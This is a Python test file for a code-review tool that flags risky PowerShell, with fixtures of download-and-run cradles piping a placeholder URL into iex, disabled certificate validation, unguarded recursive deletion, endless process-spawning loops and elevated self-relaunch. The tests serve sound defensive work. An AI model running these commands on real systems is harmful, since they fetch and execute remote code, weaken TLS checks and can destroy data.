import unittest

from devpro import powershell, review


def problems(code):
    return [f[2] for f in review.check(code, ".ps1")]


class PowerShell(unittest.TestCase):
    def check(self, word, bad, good):
        for code in bad:
            self.assertTrue(any(word in p for p in problems(code)), code)
        for code in good:
            self.assertFalse(any(word in p for p in problems(code)), code)

    def test_run_text(self):
        self.check("como código", ["Invoke-Expression $comando", "iex $x"],
                   ["# iex $x", "<#\n iex $x\n#>", "Write-Host 'nunca use iex aqui'", "& $programa @lista"])
        self.check("Baixa da internet", ["irm https://exemplo.test/a.ps1 | iex",
                                         "iex (New-Object Net.WebClient).DownloadString('https://exemplo.test')"],
                   ["irm https://exemplo.test/dados.json"])

    def test_certificate(self):
        self.check("certificado", ["[Net.ServicePointManager]::ServerCertificateValidationCallback = { $true }",
                                   "Invoke-RestMethod $u -SkipCertificateCheck"],
                   ["Invoke-RestMethod $u"])

    def test_delete(self):
        self.check("variável", ['Remove-Item "$pasta\\*" -Recurse -Force', "rm $destino\\cache -r"],
                   ['if (-not $pasta) { return }\nRemove-Item "$pasta\\*" -Recurse',
                    'Remove-Item "$env:TEMP\\meu" -Recurse', 'Remove-Item "$PSScriptRoot\\build" -Recurse',
                    "Remove-Item $arquivo", 'Remove-Item "$pasta\\a.txt"'])

    def test_endless(self):
        self.check("Laço sem saída", ["while ($true) { Start-Process notepad }", "for(;;) { $i++ }"],
                   ["while ($true) { if ($i -gt 3) { break }; $i++ }", "while ($i -lt 3) { $i++ }"])

    def test_relaunch(self):
        self.check("reabre", ['Start-Process powershell -Verb RunAs -ArgumentList "-File $PSCommandPath"'],
                   ['if (-not $p.IsInRole($admin)) { Start-Process powershell -ArgumentList "-File $PSCommandPath" }',
                    "Start-Process notepad"])

    def test_empty_catch(self):
        self.check("catch vazio", ["try { a } catch { }"],
                   ["try { a } catch { Write-Warning $_ }", "try { a } catch { # pode não existir\n }"])

    @unittest.skipUnless(powershell.shell(), "no PowerShell here")
    def test_syntax(self):
        self.check("não conseguiu ler", ["function a {\n  Write-Host 'oi'\n"], ["function a { Write-Host 'ação' }"])
        found = list(powershell.syntax("$a = 1\n$b = (\n"))
        self.assertEqual(len(found), 1)
        self.assertEqual(list(powershell.syntax("$a = @{\n__ARQUIVOS__\n}\n")), [])


if __name__ == "__main__":
    unittest.main()
